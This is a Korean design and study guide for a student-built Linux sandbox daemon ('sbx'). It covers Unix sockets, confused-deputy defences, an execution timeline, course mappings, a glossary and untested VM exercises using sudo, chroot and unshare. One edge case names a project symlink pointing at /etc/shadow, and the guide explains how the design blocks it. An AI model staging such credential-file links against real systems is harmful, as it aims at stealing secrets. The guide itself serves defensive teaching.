**소켓(socket)** 은 프로세스 간 양방향 통신 창구임. 수업 ch11·ch12에서 만든 TCP 서버와 호출 순서가 같고, **주소만 IP·포트 대신 파일 경로**임. 이것이 **유닉스 도메인 소켓(`AF_UNIX`)** 임(수업 코드 ch13).

| | 파이프 | 유닉스 소켓 |
|---|---|---|
| 방향 | 단방향 | 양방향 |
| 연결 상대 | 친척 프로세스 | 경로를 아는 아무 프로세스 |
| 다중 클라이언트 | 불편 | `accept`로 클라이언트별 연결 |

```text
서버(sbxd)                    클라이언트(sbx)
socket(AF_UNIX)
bind("/run/sbx/sbxd.sock")
chown, chmod 0600
listen
accept  ◀─────────────────   connect
read/write  ◀───────────▶    write/read
```

### [변경] 단일 사용자 소켓: 누가 접속했는가

root 데몬이 요청 본문의 `"uid": 0`을 믿으면 아무나 root 행세를 함. 기존 설계는 커널에게 상대의 uid를 물었음(`SO_PEERCRED`). 축소안은 이것을 "소켓 파일 권한"으로 바꾸자고 했는데, 그대로는 안 됨.

**[보완]** 파일 권한은 **누가 접속할 수 있는가**만 정함. **누가 접속했는가**는 알려 주지 않음. 0660 그룹 소켓이면 그룹원 누구나 접속하고, 요청 본문의 uid를 마음대로 적을 수 있음.

그래서 질문 자체를 없앰. 데몬은 등록 사용자 한 명을 위해서만 일함.

```sh
sudo sbxd --user kangmin
```

1. `getpwnam("kangmin")`으로 uid, gid를 얻음.
2. 소켓을 `bind`한 뒤 `chown`으로 kangmin 소유, `chmod`로 0600(소유자만 읽기·쓰기)으로 바꿈. ch03의 `chmod`, `chown`임.
3. 다른 사용자가 `connect`하면 커널이 `EACCES`로 거부함. 소켓에 접속하려면 쓰기 권한이 필요하기 때문임.
4. 그러니 접속한 사람은 kangmin(또는 root)뿐임. 요청 본문에는 uid가 없고, 모든 실행은 kangmin의 uid로 돔.

팀원은 각자 자기 VM에서 자기 이름으로 데몬을 띄우므로 이 제한이 문제가 되지 않음.

### 대리인 혼동은 여전히 막아야 함

**대리인 혼동(confused deputy)** 은 권한 없는 사용자가 권한 있는 대리인을 시켜 자기가 못 하는 일을 하는 문제임. 등록 사용자 한 명이어도 생김. 프로젝트 경로로 `/etc`를 주면 root 데몬이 `/etc`를 복사하고 `apply`로 덮어쓸 수 있음.

막는 벽은 둘임.

1. **경로 검사**: 프로젝트는 `stat`의 `st_uid`가 등록 사용자인 디렉터리만 받음. `--ro`는 등록 사용자 소유이거나 다른 사용자 읽기 권한이 있어야 함.
2. **권한 낮춘 자식**: 복사와 `apply`는 uid를 등록 사용자로 낮춘 자식이 함(10장). 검사에 구멍이 있어도 사용자가 못 쓰는 파일은 못 씀.

### 메시지 형식

**줄 단위 JSON(JSON Lines, `.jsonl`)** 은 한 줄에 JSON 객체 하나를 쓰는 형식임. `\n`까지 읽으면 메시지 하나가 끝남. 사람이 읽을 수 있고 `grep`, `jq`로 다룰 수 있음. (예시)

```json
{"op":"run","project":"/home/kangmin/app","argv":["pytest"],"timeout":60}
```

### 감사 로그와 O_APPEND

**감사 로그(audit log)** 는 "언제 무엇을 했는가" 기록임. `O_APPEND`로 파일을 열면 "끝으로 이동 + 쓰기"를 커널이 한 번에 처리해 위치가 겹치지 않음(ch05). 축소판은 여기에 더해 감사 로그 스레드 하나만 이 파일에 씀. 다른 스레드는 큐에 넣고 조건 변수로 깨움.

### 스레드와 뮤텍스

12장의 스레드들은 메모리를 공유하므로(3장) 같은 실행 테이블을 동시에 건드리면 값이 망가짐.

- **뮤텍스(mutex)**: 한 번에 한 스레드만 들어가는 자물쇠임. 축소판은 실행 테이블에 하나, 감사 로그 큐에 하나를 둠.
- **조건 변수(condition variable)**: "큐에 로그가 들어올 때까지 잠듦"처럼 조건을 기다림. `pthread_cond_wait`가 뮤텍스를 풀고 잠들었다가 깨어나면 다시 잠금(ch14).

**[보완] 멀티스레드에서 clone할 때의 주의.** `clone`된 자식에는 부른 스레드 하나만 복사됨. 다른 스레드가 mutex를 잡고 있던 순간이면 자식 안에서 그 mutex는 영원히 잠긴 채임. `malloc`도 내부에 잠금이 있음. 그래서 자식은 mutex와 `malloc`을 쓰지 않고, 미리 준비한 버퍼와 시스템 콜만 씀.

### TUI

`sbx top`은 ncurses 프로그램임. termios로 raw 모드와 커서 제어를 다룬 내용을 라이브러리가 대신 해 줌.

- **수신 스레드**가 소켓을 `read`해 상태 구조체를 mutex로 갱신함.
- **main 스레드**는 `timeout(200)`을 건 `getch`로 키를 기다리며 화면을 그림. ncurses 함수는 main 스레드만 부름.
- 창 크기가 바뀌면 ncurses가 `KEY_RESIZE`를 돌려줌. **[변경]** 기존: `SIGWINCH`를 직접 처리. → 지금: ncurses에 맡김.
- **[변경] 로그 뷰어**: 기존: 로그 파일을 `mmap`. → 지금: `lseek`으로 끝에서 64KB 앞으로 옮겨 `read`하고, 위로 스크롤하면 그 앞 64KB를 읽음(ch05). 큰 로그도 화면에 보이는 만큼만 읽음.

---

## 14장. 실행 하나를 시간순으로 따라가기

> **[변경]** 기존: 14장 spike.c를 시간순으로 따라가기. → 지금: `spike.c`는 기존 설계(overlay, pivot_root, seccomp, epoll)라 그대로 따라갈 수 없음. 축소판 명세서의 생성 순서를 따라감.

`sbx run -- pytest`를 실행하면 이렇게 진행됨. 오른쪽은 이 문서의 장임.

```text
sbx (CLI)
 connect("/run/sbx/sbxd.sock")                          13장
 write({"op":"run",...})
                         sbxd 연결 스레드
                          read → 요청 해석                12장
                          stat으로 프로젝트 검사            13장
                          mkdir runs/a3f2, chown          10장
                          fork ─▶ 복사 자식: setresuid → copy_tree → base.lst → exit   10장
                          waitpid(복사 자식)
                          mkdir cgroup, 한도 쓰기          8장
                          pipe × 2 (동기화, 출력)          2장
                          clone(NEWPID|NEWNS|NEWUTS|NEWIPC|NEWNET)   7장
                                     │
                                     ▼ 자식 = 샌드박스 PID 1
                          cgroup.procs ← 자식 PID          8장
                          close(sync_w) ──────────▶  read(sync_r)에서 깨어남
                                                     필요 없는 fd 모두 close    13장
                                                     MS_PRIVATE, tmpfs 루트      4장
                                                     /usr ro·nosuid bind         4, 5장
                                                     /work ← 사본 bind           10장
                                                     /proc 마운트                7장
                                                     루트 ro 재마운트
                                                     chroot, chdir("/work")      9장
                                                     fork ─▶ 손자
                                                             setgroups, setresgid, setresuid   5장
                                                             prctl(NO_NEW_PRIVS)               5장
                                                             dup2(out_w → 1, 2), 환경 변수 비움
                                                             execvp("pytest")                   3장
                                                     waitpid(-1) 반복, 손자가 끝나면 그 코드로 exit   3장
                          실행 스레드가 됨
                          read(out_r) → out.log, 클라이언트   12장
                          EOF → waitpid(PID 1) → 판정          12장
                          감사 로그 큐에 넣음                   13장
                          사본 순회 → 변경 목록                10장
```

### 조립 순서가 왜 이렇게 고정인가

| 순서를 바꾸면 | 생기는 일 |
|---|---|
| 전파 private 전에 마운트 | 안쪽 마운트가 호스트로 샘(4장) |
| cgroup 넣기 전에 자식이 진행 | 제한 없이 메모리를 쓸 수 있음(8장) |
| fd 닫기를 빼먹음 | 다른 실행의 EOF가 늦어지고, 밖을 가리키는 fd로 chroot를 벗어날 수 있음(9, 12장) |
| `chroot` 뒤 `chdir` 생략 | 현재 디렉터리가 새 루트 밖에 남음(9장) |
| uid를 먼저 내리고 `chroot` | `chroot`가 `EPERM`으로 실패함(5장) |
| `setresuid`를 `setresgid`보다 먼저 | gid를 바꿀 권한이 사라짐(5장) |
| `no_new_privs` 생략 | `sudo`로 root를 되찾을 수 있음(5장) |

> **[변경]** 기존 표에 있던 "seccomp를 마운트 작업 전에 설치", "no_new_privs 없이 seccomp 설치" 줄은 삭제함.

---

## 15장. 명세서 섹션별 안내와 수업 챕터

### 명세서 섹션 → 이 문서의 장

| 명세서 섹션 | 필요한 장 |
|---|---|
| 변경 요약 | 0장, 이 문서의 [기존 가이드와 달라진 점](#기존-가이드와-달라진-점) |
| 개요, 현실성 판단 | 0, 7, 11장 |
| 시스템 구조 | 12, 13장 |
| 샌드박스 생성 순서 | 14장, 그리고 4, 5, 7, 8, 9장 |
| 파일시스템 구성 | 4, 9, 10장 |
| 자원 제한과 종료 이유 | 6, 8, 12장 |
| 변경 검토 | 10장 |
| seccomp (삭제) | 11장 |
| 감사 로그, 데몬 프로토콜과 권한 | 13장 |
| TUI | 13장 |
| 기법 매핑 | 아래 수업 챕터 표 |
| 검증 계획 | 부록 B |

### 수업 챕터 → sbx에서 쓰는 곳

수업 코드 `system-programming-수업-코드/` ch 폴더 기준임. 2024년 슬라이드에 없는 것은 "코드만"으로 표시함.

| 수업 | 배운 것 | sbx에서 쓰는 곳 | 이 문서 |
|---|---|---|---|
| ch02 | `open`, `read`, `write`, cp | 프로젝트 복사, 출력 저장, 요청 읽기 | 10, 12장 |
| ch03 | `stat`, `opendir`, `readdir`, `chmod`, `chown` | 경로 검사, 사본 순회, 소켓 권한 | 10, 13장 |
| ch05 | `lseek`, `O_APPEND`, `fcntl` | 로그 뷰어, 감사 로그 | 13장 |
| ch07 | `sigaction`, ncurses | 데몬 종료 플래그, `sbx top` | 12, 13장 |
| ch08 | `fork`, `exec`, `wait` | 복사·apply 자식, PID 1, 실제 명령 | 3, 14장 |
| ch10 | `pipe`, `dup2` | 출력 수집, 시작 동기화 | 8, 12장 |
| ch11, ch12 | `socket`, `bind`, `listen`, `accept`, `waitpid` | 데몬 소켓, 종료 회수 | 12, 13장 |
| ch13 (코드만) | `AF_UNIX` | 데몬 소켓 주소 | 13장 |
| ch14 | `pthread`, mutex, 조건 변수, `usleep` | 데몬 스레드 구조, 감사 로그 큐 | 12, 13장 |
| 수업 밖 | namespace, `mount`, `chroot`, cgroup v2, 권한 낮추기, `lstat` | 격리의 뼈대 | 4, 5, 7, 8, 9, 10장 |

---

## 마무리 확인

### 혼자 설명해 보기

자료를 덮고 팀원에게 설명해 볼 것.

1. 프로세스는 왜 세상을 커널에게 물어보고, 이것이 샌드박스와 어떻게 이어지는가.
2. `chroot`만으로는 왜 안전하지 않고, 축소판은 무엇을 더해 안전하게 만드는가.
3. seccomp이 없는데 샌드박스 안에서 `unshare -Ur`이 왜 실패해야 하는가.
4. 실행 A의 EOF가 실행 B 때문에 늦어질 수 있는 이유와 막는 방법은 무엇인가.
5. 소켓을 0600으로 두면 무엇이 보장되고, 무엇은 여전히 따로 막아야 하는가.

### 극단 상황

**샌드박스 안의 프로세스가 `fork`를 무한히 부르며 번호를 바꾼다면?**

PID 하나씩 죽이는 방식은 따라잡지 못함. 그러나 `pids.max`가 먼저 `fork`를 실패시키고, 시간 초과 때 `cgroup.kill`이 묶음 전체를 한 번에 죽임. 끝으로 PID 1이 사라지면 namespace의 나머지도 커널이 죽임.

**에이전트가 `/work`에 50GB를 쓰려 하면?**

사본은 ext4에 있으므로 메모리 한도에 안 걸림. 디스크가 가득 차면 VM이 작업 불능이 됨. 아직 막는 장치가 없고 명세서 리스크에 남아 있음. 데모에서는 크게 쓰지 않음.

**프로젝트에 `secret -> /etc/shadow` 링크가 있으면?**

복사할 때 `lstat`으로 링크임을 알고 링크 그대로 복사함. 샌드박스 안에서 따라가도 `/etc/shadow`는 새 루트에 없음. 복사가 사용자 uid로 돌기 때문에, 링크를 따라가는 버그가 있어도 읽기가 실패함.

**에이전트가 실행 중에 사람이 같은 파일을 고치면?**

사본에서 도는 명령은 사람의 수정을 보지 못함. `apply` 때 원본의 크기·수정 시각이 base와 다르므로 그 파일은 반영하지 않고 충돌로 알림.

### 이어서 볼 자료

- man page: `namespaces(7)`, `pid_namespaces(7)`, `mount_namespaces(7)`, `clone(2)`, `chroot(2)`, `mount(2)`, `capabilities(7)`, `unix(7)`, `rename(2)`, `pthread_cond_wait(3)`
- [clone(2) 변경 이력: chroot 상태의 CLONE_NEWUSER EPERM](https://git.tldp.org/LDP/man-pages/commit/16853a31ee3c4e11753eb2f7ea57a606a1c9c6f3)
- 커널 문서: [cgroup v2](https://docs.kernel.org/admin-guide/cgroup-v2.html)
- 책: *The Linux Programming Interface* (Michael Kerrisk), *Understanding Unix/Linux Programming* (Molay, 수업 교재)

---

## 부록 A. 용어 사전

> **[변경]** 기존 사전에서 BPF, clone3, copy-up, epoll, lower·upper·merged, mmap, opaque, overlayfs, pidfd, pivot_root, ptrace(11장 항목), SO_PEERCRED, seccomp, timerfd, TOCTOU, whiteout, xattr을 뺐음. 새 용어는 **굵게** 표시함.

| 용어 | 한 줄 설명 | 장 |
|---|---|---|
| AppArmor | 프로그램별 행동을 제한하는 리눅스 보안 모듈 | 5 |
| **apply 충돌** | 실행 중 원본이 바뀌어 반영하지 않는 파일 | 10 |
| audit log | 무엇을 했는지 남기는 기록 | 13 |
| **base.lst** | 복사 직후의 사본·원본 상태 목록 | 10 |
| bind mount | 기존 디렉터리를 다른 위치에도 보여 줌 | 4 |
| block | 파일 시스템이 디스크를 다루는 단위. 보통 4KB | 4 |
| **blocking 호출** | 사건이 올 때까지 멈추는 호출 (`read`, `accept`, `waitpid`) | 12 |
| bubblewrap | 프로그램을 격리하는 작은 도구 | 0 |
| capability | root 권한을 쪼갠 단위 | 5, 11 |
| **CAP_SYS_CHROOT** | `chroot`를 부를 수 있는 capability | 9, 11 |
| cgroup | 프로세스 묶음의 자원 제한 | 8 |
| **cgroup.kill** | 1을 쓰면 cgroup의 모든 프로세스를 죽이는 파일 | 8, 12 |
| chroot | 프로세스의 `/` 기준을 바꿈 | 9 |
| clone | 플래그로 세부 조정하는 `fork` | 3, 7 |
| **confused deputy** | 권한 있는 대리인을 시켜 못 하는 일을 하는 문제 | 13 |
| COW | 쓸 때 복사 | 6 |
| daemon | 터미널 없이 도는 서비스 | 13 |
| **D, M, A** | 삭제, 수정, 추가 판정 | 10 |
| **EACCES** | 권한 거부. 0600 소켓에 남이 접속할 때 | 1, 13 |
| **EOF** | 파이프 쓰기 끝이 모두 닫혀 `read`가 0을 돌려줌 | 2, 12 |
| errno | 시스템 콜 실패 이유 번호 | 1 |
| ext4 | 리눅스 기본 디스크 파일 시스템 | 4 |
| fd | 프로세스의 열린 파일 번호 | 2 |
| /etc/fstab | 부팅 때 붙일 마운트 목록 | 4 |
| inode | 파일 속성 구조체 | 4 |
| IPC namespace | System V 프로세스 간 통신 객체 분리 | 7 |
| kernel | 하드웨어를 다루는 관리자 프로그램 | 1 |
| **KEY_RESIZE** | 창 크기가 바뀌었다고 ncurses가 돌려주는 키 | 13 |
| lo, loopback | 자기 자신과 통신하는 가상 장치 | 7 |
| **lseek** | 파일의 읽기·쓰기 위치를 옮김 | 13 |
| **lstat** | 심볼릭 링크를 따라가지 않는 `stat` | 10 |
| **관리 스레드** | 100ms마다 마감 시각과 자원을 확인하는 데몬 스레드 | 12 |
| memory.max | cgroup 전체 메모리 상한 파일 | 8 |
| memory.swap.max | cgroup 스왑 상한 파일 | 6, 8 |
| mkfs | 파티션에 파일 시스템 형식을 기록 | 4 |
| MNT_DETACH | 사용 중이어도 트리에서 먼저 뗌 | 4 |
| mount | 파일 시스템을 트리에 붙임 | 4 |
| mount namespace | 프로세스들이 공유하는 마운트 표 단위 | 4, 7 |
| mount point | 파일 시스템이 붙은 디렉터리 | 4 |
| mountinfo | 프로세스가 속한 마운트 표를 보여 주는 `/proc` 파일 | 4 |
| MS_NOSUID | 이 마운트의 setuid 비트를 무시함 | 5, 9 |
| MS_PRIVATE | 마운트 전파 끊기 | 4 |
| mutex | 한 번에 한 스레드만 들어가는 자물쇠 | 13 |
| namespace | 커널 표를 프로세스별로 나눔 | 7 |
| no_new_privs | `exec`로 권한이 늘지 않게 함 | 5 |
| OOM | 메모리 부족으로 프로세스를 죽임 | 6, 8 |
| page, page fault | 메모리 단위, 첫 접근 때의 커널 진입 | 6 |
| partition | 디스크를 나눈 구역 | 4 |
| pid namespace | 프로세스 번호 표를 나눔 | 7 |
| PID 1 | 고아를 거두는 첫 프로세스 | 3 |
| /proc, procfs | 커널이 만들어 보여 주는 프로세스 정보 | 2 |
| propagation | 마운트 변화의 복제 여부 | 4 |
| reap | 좀비를 `wait`로 거둠 | 3 |
| **rename 원자성** | 같은 파일 시스템 안에서 이름이 한 번에 바뀜 | 10 |
| RSS | 실제 RAM을 차지하는 크기 | 6 |
| setuid | 파일 주인 권한으로 실행 | 5 |
| **sig_atomic_t 플래그** | 시그널 핸들러가 안전하게 쓸 수 있는 변수 | 12 |
| **단일 사용자 소켓** | 등록 사용자만 접속할 수 있는 0600 소켓 | 13 |
| **사본** | 실행 전에 복사한 프로젝트 (`runs/<id>/work`) | 10 |
| **실행 스레드** | 출력을 읽고 종료를 회수하는 실행별 스레드 | 12 |
| strace | 시스템 콜 추적 도구 | 1 |
| superblock | 파일 시스템 전체 정보 | 4 |
| swap | RAM 페이지를 내보내는 디스크 공간 | 6 |
| symlink | 다른 경로를 적은 파일 | 4, 10 |
| /sys, sysfs | 커널 객체를 보여 주는 가상 파일 시스템 | 2 |
| syscall | 커널에게 보내는 요청 | 1 |
| task_struct | 커널의 프로세스 구조체 | 3 |
| tmpfs | 메모리에 파일을 저장 | 4 |
| uid, gid | 사용자, 그룹 번호 | 5 |
| unshare | 현재 프로세스를 새 namespace로 옮김 | 7, 11 |
| user namespace | 안에서만 root가 되는 namespace. chroot 상태면 생성 불가 | 5, 11 |
| UTS namespace | 호스트 이름 분리 | 7 |
| veth, bridge | namespace를 잇는 가상 랜선, 스위치 | 7 |
| VFS | 파일 호출을 담당자에게 넘기는 커널 계층 | 2 |
| VM | 자기 커널을 가진 가상 컴퓨터 | 0, 7 |
| zombie | 끝났지만 `wait`를 기다리는 프로세스 | 3 |

---

## 부록 B. VM에서 직접 해보기

> **[변경]** 기존 부록의 overlayfs 실습을 빼고, chroot·사본·user namespace 규칙 실습을 넣었음. namespace, cgroup, 마운트 실습은 기존 가이드 부록 B와 같으니 그쪽을 봄.

**아래 명령은 아직 VM에서 실행해 보지 못했음.** sudo에 비밀번호가 필요해 VM 터미널에서 직접 돌려야 함. VM 스냅샷을 만든 뒤 실행할 것.

### root 없이 가능한 것

```sh
cat /proc/self/status | grep -E "Pid|Uid|Cap|NoNewPrivs"
ls -l /proc/self/ns/
strace -f -e trace=clone,execve,wait4 sh -c '/bin/true'
```

### chroot: 경로가 사라지는가

```sh
mkdir -p ~/cr/usr ~/cr/proc
sudo mount --bind /usr ~/cr/usr
sudo mount -o remount,bind,ro,nosuid ~/cr/usr
ln -s usr/bin ~/cr/bin; ln -s usr/lib ~/cr/lib
sudo chroot ~/cr /bin/sh -c 'ls /; ls /home'   # home 없음
sudo umount ~/cr/usr; rm -rf ~/cr
```

### user namespace 규칙 (명세서 T8c의 맨손 버전)

```sh
unshare -Ur true; echo "chroot 밖: $?"         # AppArmor 제한 때문에 실패할 수 있음 (5장)
sudo unshare -m sh -c '
  mkdir -p /tmp/cr2/usr && mount --bind /usr /tmp/cr2/usr &&
  ln -sf usr/bin /tmp/cr2/bin && ln -sf usr/lib /tmp/cr2/lib &&
  chroot /tmp/cr2 /usr/bin/unshare -U true; echo "chroot 안: $?"'
sudo rm -rf /tmp/cr2
```

chroot 안의 결과가 0이 아니고 `Operation not permitted`이면 11장의 규칙이 이 커널에서 동작하는 것임. root로 실행했는데도 실패해야 함. 이 규칙은 capability와 상관없이 chroot 상태를 보기 때문임.

### 사본 비교: cp와 ls로 손으로 해보기

```sh
mkdir -p ~/lab/app/src; echo 'int main(){}' > ~/lab/app/src/main.c; echo hi > ~/lab/app/README
cp -a ~/lab/app ~/lab/copy
find ~/lab/copy -printf '%y %s %T@ %P\n' | sort -k4 > ~/lab/base.lst
rm ~/lab/copy/README; echo '// x' >> ~/lab/copy/src/main.c; touch ~/lab/copy/NEW
find ~/lab/copy -printf '%y %s %T@ %P\n' | sort -k4 > ~/lab/now.lst
diff ~/lab/base.lst ~/lab/now.lst     # README 삭제, main.c 수정, NEW 추가가 보임
ls ~/lab/app                          # 원본은 그대로
rm -rf ~/lab
```

`sbx`의 `review.c`가 C로 하는 일이 이 다섯 줄과 같음.

### 소켓 권한

```sh
python3 -c 'import socket,os; s=socket.socket(socket.AF_UNIX); s.bind("/tmp/t.sock"); os.chmod("/tmp/t.sock",0o600); s.listen(); input()' &
sudo -u nobody python3 -c 'import socket; socket.socket(socket.AF_UNIX).connect("/tmp/t.sock")'
# PermissionError: [Errno 13] Permission denied 가 나와야 함
kill %1; rm /tmp/t.sock
```
